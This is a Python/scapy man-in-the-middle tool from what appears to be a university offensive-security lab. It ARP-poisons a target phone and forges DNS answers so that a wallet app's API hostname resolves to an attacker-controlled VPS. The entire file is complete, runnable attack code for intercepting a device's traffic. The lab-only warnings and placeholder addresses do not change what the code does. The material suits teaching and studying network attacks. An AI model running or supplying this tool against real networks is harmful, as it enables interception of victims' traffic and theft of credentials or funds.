#!/usr/bin/env python3
"""
Lab MITM tool: ARP spoofing + DNS spoofing in one Python/scapy process.

LABORATORY USE ONLY (Lab on Offensive Computer Security, FSB group 35):
  - Run on the attacker machine (Kali) on the SAME L2 lab network as YOUR OWN
    test phone.
  - It tells the test phone that the attacker machine is the gateway (ARP), and
    answers DNS for the wallet's API hostname with the lab VPS IP (DNS).
  - Only the configured target IP is poisoned, and only the configured hostname
    is spoofed; all other DNS is forwarded unchanged.

Requires: scapy, and IP forwarding + NAT already enabled on the host
(see 01_forward_nat.sh). Run as root.

Example:
  sudo python3 mitm.py \
      --target 192.168.1.50 \
      --gateway 192.168.1.1 \
      --iface wlan0 \
      --domain api.example-lab.test \
      --vps-ip 203.0.113.10
"""
from __future__ import annotations

import argparse
import signal
import sys
import threading
import time

try:
    from scapy.all import (  # type: ignore
        ARP,
        DNS,
        DNSRR,
        IP,
        UDP,
        Ether,
        conf,
        get_if_hwaddr,
        send,
        sendp,
        sniff,
        srp,
    )
except ImportError:
    sys.exit("scapy not installed. Run: pip install scapy  (or apt install python3-scapy)")

_stop = threading.Event()


def resolve_mac(ip: str, iface: str) -> str:
    """ARP-resolve an IP on the lab network to its MAC."""
    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
        timeout=3,
        retry=2,
        iface=iface,
        verbose=False,
    )
    for _, rcv in ans:
        return rcv.hwsrc
    raise SystemExit(f"[!] Could not resolve MAC for {ip} on {iface}. Is it online?")


def arp_poison_loop(target_ip, target_mac, gateway_ip, iface, interval=2.0):
    """Tell the target that gateway_ip is at our MAC (one-way; NAT handles return)."""
    attacker_mac = get_if_hwaddr(iface)
    pkt = Ether(dst=target_mac) / ARP(
        op=2, psrc=gateway_ip, pdst=target_ip, hwdst=target_mac, hwsrc=attacker_mac
    )
    print(f"[*] ARP: telling {target_ip} that {gateway_ip} is at {attacker_mac}")
    while not _stop.is_set():
        sendp(pkt, iface=iface, verbose=False)
        _stop.wait(interval)


def arp_restore(target_ip, target_mac, gateway_ip, gateway_mac, iface):
    """Send correct ARP mappings to clean up the target's table."""
    pkt = Ether(dst=target_mac) / ARP(
        op=2, psrc=gateway_ip, pdst=target_ip, hwdst=target_mac, hwsrc=gateway_mac
    )
    sendp(pkt, iface=iface, count=5, verbose=False)
    print("[*] ARP table of target restored.")


def make_dns_handler(target_ip, domain, vps_ip, iface):
    domain = domain.rstrip(".").lower()

    def handler(pkt):
        if _stop.is_set():
            return
        if not (pkt.haslayer(DNS) and pkt.haslayer(IP) and pkt.haslayer(UDP)):
            return
        dns = pkt[DNS]
        if dns.qr != 0 or dns.qd is None:  # queries only
            return
        if pkt[IP].src != target_ip:  # only our target
            return
        qname = pkt[DNS].qd.qname.decode("utf-8", "replace").rstrip(".").lower()
        if qname != domain:
            return  # forward everything else untouched (kernel does it)

        spoof = (
            IP(src=pkt[IP].dst, dst=pkt[IP].src)
            / UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport)
            / DNS(
                id=dns.id,
                qr=1,
                aa=1,
                qd=dns.qd,
                an=DNSRR(rrname=dns.qd.qname, ttl=60, rdata=vps_ip),
            )
        )
        send(spoof, iface=iface, verbose=False)
        print(f"[+] DNS spoof: {qname} -> {vps_ip}  (asked by {target_ip})")

    return handler


def main():
    ap = argparse.ArgumentParser(description="Lab ARP+DNS MITM (authorized lab use only)")
    ap.add_argument("--target", required=True, help="test phone IP")
    ap.add_argument("--gateway", required=True, help="real gateway IP")
    ap.add_argument("--iface", required=True, help="attacker interface, e.g. wlan0")
    ap.add_argument("--domain", required=True, help="API hostname to spoof")
    ap.add_argument("--vps-ip", required=True, help="lab VPS IP to return for --domain")
    ap.add_argument("--interval", type=float, default=2.0, help="ARP re-send interval (s)")
    args = ap.parse_args()

    conf.iface = args.iface
    conf.verb = 0

    print("[*] Resolving MACs...")
    target_mac = resolve_mac(args.target, args.iface)
    gateway_mac = resolve_mac(args.gateway, args.iface)
    print(f"[*] target  {args.target} -> {target_mac}")
    print(f"[*] gateway {args.gateway} -> {gateway_mac}")

    def on_sig(_sig, _frm):
        print("\n[*] Stopping, restoring ARP...")
        _stop.set()

    signal.signal(signal.SIGINT, on_sig)
    signal.signal(signal.SIGTERM, on_sig)

    arp_thread = threading.Thread(
        target=arp_poison_loop,
        args=(args.target, target_mac, args.gateway, args.iface, args.interval),
        daemon=True,
    )
    arp_thread.start()

    handler = make_dns_handler(args.target, args.domain, args.vps_ip, args.iface)
    print(f"[*] Sniffing DNS from {args.target} for {args.domain}. Ctrl+C to stop.")
    try:
        sniff(
            filter=f"udp port 53 and host {args.target}",
            prn=handler,
            iface=args.iface,
            stop_filter=lambda _p: _stop.is_set(),
        )
    finally:
        _stop.set()
        time.sleep(0.2)
        arp_restore(args.target, target_mac, args.gateway, gateway_mac, args.iface)
        print("[*] Done.")


if __name__ == "__main__":
    main()
